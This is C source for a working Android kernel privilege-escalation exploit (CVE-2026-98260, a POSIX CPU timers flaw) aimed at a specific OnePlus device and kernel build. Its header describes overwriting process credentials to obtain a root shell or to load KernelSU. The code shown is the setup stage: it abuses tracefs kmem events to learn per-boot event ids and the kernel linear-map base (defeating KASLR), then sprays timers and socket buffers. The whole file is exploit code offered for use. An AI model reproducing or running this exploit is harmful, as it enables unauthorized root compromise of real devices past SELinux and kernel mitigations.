/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : OnePlus PKX110 (SM8650 / sun), Android 17
 * Kernel : 6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android15-6.6 module.
 *     The parent parks with its socket buffers holding the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>

#include "posix_timer_internal.h"

static struct ptimer_state state = {
    .ready_w = -1, .ack_r = -1, .tid_w = -1,
    .timer_go_r = -1, .timer_go_w = -1,
    .cpu = CPU_TRIG,
    .rawfd = {-1, -1, -1, -1, -1, -1, -1, -1},
};

struct ptimer_state *ptimer_state(void)
{
    return &state;
}

void ptimer_slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            ptimer_logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

void ptimer_logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}

/* Small tracefs files hold one number; -1 when this domain cannot read it. */
static long rd_long(const char *p)
{
    char buf[64];
    int fd = open(p, O_RDONLY);
    ssize_t r;

    if (fd < 0)
        return -1;
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0)
        return -1;
    buf[r] = 0;
    return strtol(buf, NULL, 10);
}

/* First number after `key` in a small tracefs file; -1 when absent. */
static long rd_kv(const char *p, const char *key)
{
    char buf[4096];
    int fd = open(p, O_RDONLY);
    ssize_t r;
    char *v;

    if (fd < 0)
        return -1;
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0)
        return -1;
    buf[r] = 0;
    v = strstr(buf, key);
    return v ? strtol(v + strlen(key), NULL, 10) : -1;
}

#define TRACE_BUFFER_MIN_KB 512L
#define TRACE_BUFFER_KB "4096"

static long trace_buffer_kb = -1; /* value in effect after ensure_trace_buffer() */

/*
 * The ring buffer is per-CPU, global and shared with every other tracer on the
 * device: some ROMs and vendor daemons leave it at a few KiB.  One sweep touches
 * a few thousand pages and pairs every pfn with its free, so a tiny buffer
 * evicts the whole window before the sweep ends and the event ids can never be
 * paired -- the run then stops before anything is written.  Raise it once, here,
 * so a first tap on a fresh install can work.
 */
static void ensure_trace_buffer(void)
{
    long kb = rd_long(TR "/buffer_size_kb");

    if (kb < 0)
    {
        ptimer_logf("[-] trace buffer size is not readable from this domain\n");
        return;
    }
    if (kb >= TRACE_BUFFER_MIN_KB)
    {
        ptimer_logf("[i] trace buffer %ld KB\n", kb);
        trace_buffer_kb = kb;
        return;
    }
    if (wr(TR "/buffer_size_kb", TRACE_BUFFER_KB) == 0)
        kb = rd_long(TR "/buffer_size_kb");
    if (kb >= TRACE_BUFFER_MIN_KB)
        ptimer_logf("[+] trace buffer raised to %ld KB\n", kb);
    else
        ptimer_logf("[-] trace buffer is still only %ld KB; one sweep needs more\n", kb);
    trace_buffer_kb = kb;
}

void ptimer_pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
unsigned ptimer_u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
unsigned long long ptimer_u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

/*
 * The events are armed blind: their per-boot ids have no readable metadata in
 * the shell domain.  The rss_stat trigger only fires while that event is being
 * traced, and some ROMs never get there, so arm the events directly as well.
 * Report once when neither path took, because nothing else can work then.
 */
static void enable_events(void)
{
    static const char *trig[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    static const char *direct[] = {
        TR "/events/kmem/kmem_cache_alloc/enable",
        TR "/events/kmem/mm_page_free/enable",
        TR "/events/kmem/mm_page_alloc/enable",
    };
    static int reported;
    int trigger_ok = 0, direct_ok = 0;

    for (unsigned i = 0; i < sizeof(trig) / sizeof(trig[0]); i++)
        trigger_ok |= wr(TR "/events/kmem/rss_stat/trigger", trig[i]) == 0;
    for (unsigned i = 0; i < sizeof(direct) / sizeof(direct[0]); i++)
        direct_ok |= wr(direct[i], "1") == 0;
    if (reported)
        return;
    reported = 1;
    if (trigger_ok || direct_ok)
        ptimer_logf("[i] tracefs events armed (trigger=%d direct=%d)\n",
                    trigger_ok, direct_ok);
    else
        ptimer_logf("[-] tracefs events could not be armed from this domain\n");
}

static void kick_rss(void);

/*
 * Undo enable_events() on a path that gives up: those events are global to the
 * kernel, and an rss_stat trigger switches them back on by itself on its next
 * firing, so drop the triggers as well as the direct enables.
 */
static void disarm_events(void)
{
    static const char *trig[] = {
        "!enable_event:kmem:kmem_cache_alloc\n",
        "!enable_event:kmem:mm_page_free\n",
        "!enable_event:kmem:mm_page_alloc\n",
    };
    static const char *off[] = {
        "disable_event:kmem:kmem_cache_alloc\n",
        "disable_event:kmem:mm_page_free\n",
        "disable_event:kmem:mm_page_alloc\n",
    };
    static const char *direct[] = {
        TR "/events/kmem/kmem_cache_alloc/enable",
        TR "/events/kmem/mm_page_free/enable",
        TR "/events/kmem/mm_page_alloc/enable",
    };

    for (unsigned i = 0; i < sizeof(direct) / sizeof(direct[0]); i++)
        wr(direct[i], "0");
    for (unsigned i = 0; i < sizeof(trig) / sizeof(trig[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", trig[i]);
    /* The enable files themselves are root-only, so the trigger is the only
     * lever here; it runs on the next rss_stat, which kick_rss() forces. */
    for (unsigned i = 0; i < sizeof(off) / sizeof(off[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", off[i]);
    kick_rss();
    usleep(20000);
    if (rd_long(TR "/events/kmem/mm_page_alloc/enable") > 0)
        ptimer_logf("[i] kmem page events are still enabled after the sweep\n");
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
void ptimer_trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(ptimer_state()->cpu);
    wr(TR "/tracing_on", "1");
}
void ptimer_trace_stop(void) { wr(TR "/tracing_on", "0"); }

long ptimer_read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

int ptimer_is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
int ptimer_scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (ptimer_u32(b, i - 4) != (unsigned)pid)
            continue;
        site = ptimer_u64(b, i);
        if ((site & 0x1fffffULL) != ptimer_state()->timer_site_low21)
            continue;
        ptr = ptimer_u64(b, i + 8);
        if (ptimer_u64(b, i + 16) != ptimer_state()->timer_alloc_size ||
            ptimer_u64(b, i + 24) != ptimer_state()->timer_alloc_size || !ptimer_is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

int ptimer_scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (ptimer_u64(b, i) != pfn || (int)ptimer_u32(b, i + 8) != 1)
            continue;
        if ((ptimer_u32(b, i - 8) & 0xffff) == ptimer_state()->t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 *
 * The trail can come back nearly empty when the device is busy or when another
 * tracer shares the ring buffer, so sweep more than once and touch a larger
 * region each round.  Pairs are collected per round and never merged across
 * rounds: a round starts from a cleared buffer and touches each page once, so
 * inside it the first record of a pfn is its allocation and the second its
 * free, while a record dropped in one round would flip those roles if it were
 * carried into the next.
 */
static int discover_page_types(unsigned char *raw)
{
    int me = getpid();
    unsigned char *m;
    long n = 0;
    int last_np = 0, cleared = 0;

    enable_events();
    for (int round = 0; round < 4; round++)
    {
        struct page_pair pairs[2048];
        struct page_pair *best = NULL;
        int np = 0;
        size_t len = (size_t)(round == 0 ? 1024 : 3584) * PAGE;

        /* Warm the allocator, then open the window on an empty buffer. */
        kick_rss();
        ptimer_trace_stop();
        if (wr(TR "/trace", "\n") != 0 && !cleared)
        {
            cleared = 1;
            ptimer_logf("[-] trace buffer could not be cleared; older records may mix in\n");
        }
        for (int c = 0; c < 8; c++)
            drain_cpu(c);
        ptimer_trace_start();
        m = mmap(NULL, len, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (m == MAP_FAILED)
        {
            ptimer_trace_stop();
            ptimer_logf("[-] page sweep %d: mmap failed\n", round);
            continue;
        }
        for (size_t i = 0; i < len; i += PAGE)
            m[i] = 1;
        munmap(m, len);
        usleep(30000);
        ptimer_trace_stop();

        n = ptimer_read_cpu(ptimer_state()->cpu, raw, 32u << 20);
        if (n <= 0)
        {
            ptimer_logf("[-] page sweep %d: no records\n", round);
            /* An empty round means the arming writes may have been swallowed. */
            if (round + 1 < 4)
                enable_events();
            continue;
        }
        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = ptimer_u64(raw, i);
            unsigned order, type;

            if (pfn >= (1ULL << 26))
                continue;
            order = ptimer_u32(raw, i + 8);
            if (order > 10)
                continue;
            if (ptimer_u32(raw, i - 4) != (unsigned)me)
                continue;
            type = ptimer_u32(raw, i - 8) & 0xffff;
            if (!type || type > 1024)
                continue;
            for (int k = 0; k < np; k++)
            {
                if (pairs[k].pfn == pfn)
                {
                    if (!pairs[k].alloc_type)
                        pairs[k].alloc_type = type;
                    else if (!pairs[k].free_type)
                        pairs[k].free_type = type;
                    pairs[k].hits++;
                    goto next;
                }
            }
            if (np < 2048)
            {
                pairs[np].pfn = pfn;
                pairs[np].alloc_type = type;
                /* No free record for this page yet; the vote below reads it. */
                pairs[np].free_type = 0;
                pairs[np].hits = 1;
                np++;
            }
        next:;
        }

        last_np = np;
        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        /* A real page-alloc id is never anyone's free record, and the other way
         * round: a flipped pair means the window opened with a stale record. */
        for (int k = 0; k < np && best; k++)
            if (pairs[k].free_type == best->alloc_type ||
                pairs[k].alloc_type == best->free_type)
                best = NULL;
        if (best)
        {
            ptimer_state()->t_page_alloc = best->alloc_type;
            ptimer_state()->t_page_free = best->free_type;
            ptimer_logf("[ids] page_alloc=%u page_free=%u pairs=%d sweeps=%d\n",
                 ptimer_state()->t_page_alloc, ptimer_state()->t_page_free,
                 np, round + 1);
            return 0;
        }
        ptimer_logf("[-] page sweep %d: no usable pair yet (bytes=%ld pairs=%d)\n",
             round, n, np);
    }

    disarm_events();
    {
        char stats[128];
        /* Read the size again: it may have been shrunk while we swept. */
        long kb = rd_long(TR "/buffer_size_kb");

        snprintf(stats, sizeof(stats), TR "/per_cpu/cpu%d/stats",
                 ptimer_state()->cpu);
        if (kb < 0)
            kb = trace_buffer_kb;
        ptimer_logf("[-] page event ids not found (bytes=%ld pairs=%d buffer=%ldKB overrun=%ld)\n",
             n, last_np, kb, rd_kv(stats, "overrun:"));
    }
    return -1;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

unsigned long long ptimer_plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    struct base_slot *tab = calloc(HSIZE, sizeof(*tab));
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    if (!tab)
        return 0;
    memset(tab, 0, HSIZE * sizeof(*tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = ptimer_u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)ptimer_u32(b, i + 8) != 1 ||
            ptimer_u32(b, i - 4) != (unsigned)pid ||
            (ptimer_u32(b, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = (unsigned long long)tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    free(tab);
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    ptimer_trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    ptimer_trace_stop();
    n = ptimer_read_cpu(ptimer_state()->cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        unsigned long long site0 = 0;
        int c = ptimer_scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        if (site0 && ptimer_state()->site_static)
            ptimer_state()->slide = site0 - ptimer_state()->site_static;

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = ptimer_u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)ptimer_u32(raw, i + 8) != 1 ||
                ptimer_u32(raw, i - 4) != (unsigned)me ||
                (ptimer_u32(raw, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        ptimer_logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static void prefill_timers(int n)
{
    struct sigevent ev;

    ptimer_state()->prefill = calloc((size_t)n, sizeof(*ptimer_state()->prefill));
    if (!ptimer_state()->prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &ptimer_state()->prefill[i]))
            break;
    }
}

static void park_forever(const char *why)
{
    static const int sigs[] = {SIGHUP, SIGINT, SIGQUIT, SIGTERM, SIGPIPE};

    ptimer_logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    /*
     * Ignore terminal/hangup signals before parking so the process can be
     * run in the foreground (logs stream to the terminal) and safely
     * detached with Ctrl-C / a closed adb shell.  Killing a parked process
     * lets init reap the stale node and can panic, so these must not land.
     */
    for (size_t i = 0; i < sizeof(sigs) / sizeof(sigs[0]); i++)
        signal(sigs[i], SIG_IGN);
    ptimer_logf("[i] terminal signals ignored; safe to close this terminal now\n");
    for (;;)
        pause();
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    ptimer_logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (ptimer_state()->pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, ptimer_state()->pool[i]))
            break;
        setsockopt(ptimer_state()->pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(ptimer_state()->pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        ptimer_state()->pool_n++;
    }
    if (!ptimer_state()->pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (ptimer_state()->rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        ptimer_state()->rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

long ptimer_read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
int ptimer_scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (ptimer_u64(b, i) != pfn || (int)ptimer_u32(b, i + 8) != 1)
            continue;
        if ((ptimer_u32(b, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
            continue;
        pid = (int)ptimer_u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&ptimer_state()->spray_tids[j]))
                return 1;
    }
    return 0;
}

void ptimer_apply_config(const struct ptimer_config *config)
{
    ptimer_state()->timer_site_low21 = config->timer_site_low21;
    ptimer_state()->site_static = config->timer_site_static;
    ptimer_state()->timer_alloc_size = config->timer_alloc_size;
    ptimer_state()->cred_req_size = config->cred_req_size;
    ptimer_state()->cred_alloc_size = config->cred_alloc_size;
    ptimer_state()->task_alloc_size = config->task_alloc_size;
    ptimer_state()->copy_process_low21 = config->copy_process_low21;
    ptimer_state()->cfg_slide = config->slide;
    ptimer_state()->image_base = config->image_base;
    ptimer_state()->root_user_off = config->root_user_off;
    ptimer_state()->init_user_ns_off = config->init_user_ns_off;
    ptimer_state()->init_ucounts_off = config->init_ucounts_off;
    ptimer_state()->init_groups_off = config->init_groups_off;
    ptimer_state()->fullcap = config->fullcap;
    ptimer_state()->cpu = config->cpu;
}

int ptimer_ready(void)
{
    return ptimer_state()->setup_done ? 1 : 0;
}

int ptimer_setup(const struct ptimer_config *config)
{
    struct rlimit rl;

    ptimer_apply_config(config);
    if (ptimer_state()->setup_done) return 0;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (!getrlimit(RLIMIT_NOFILE, &rl)) {
        rl.rlim_cur = rl.rlim_max;
        if (rl.rlim_cur > 65536)
            rl.rlim_cur = 65536;
        (void)setrlimit(RLIMIT_NOFILE, &rl);
    }
    ptimer_pin(ptimer_state()->cpu);
    ptimer_logf("[+] ptimer setup pid=%d cpu=%d\n", getpid(), ptimer_state()->cpu);
    ensure_trace_buffer();
    enable_events();
    kick_rss();
    usleep(50000);
    if (!ptimer_state()->raw) {
        ptimer_state()->raw = malloc(48u << 20);
        if (!ptimer_state()->raw) {
            ptimer_logf("[-] ptimer raw buffer allocation failed\n");
            disarm_events();
            return -1;
        }
    }
    if (discover_page_types(ptimer_state()->raw) != 0) {
        ptimer_logf("[-] ptimer page ids discovery failed; the kernel tracepoints stayed silent\n");
        ptimer_logf("[-] the device was left unchanged; reboot it and run again\n");
        return -1;
    }
    if (!calibrate_base(ptimer_state()->raw)) {
        ptimer_logf("[-] ptimer base calibration failed\n");
        disarm_events();
        return -1;
    }
    prefill_timers(PREFILL_TIMERS);
    ensure_pool();
    ensure_raw();
    ptimer_state()->setup_done = 1;
    ptimer_logf("[+] ptimer setup complete base=%#llx slide=%#llx\n", ptimer_state()->base, ptimer_state()->slide);
    return 0;
}
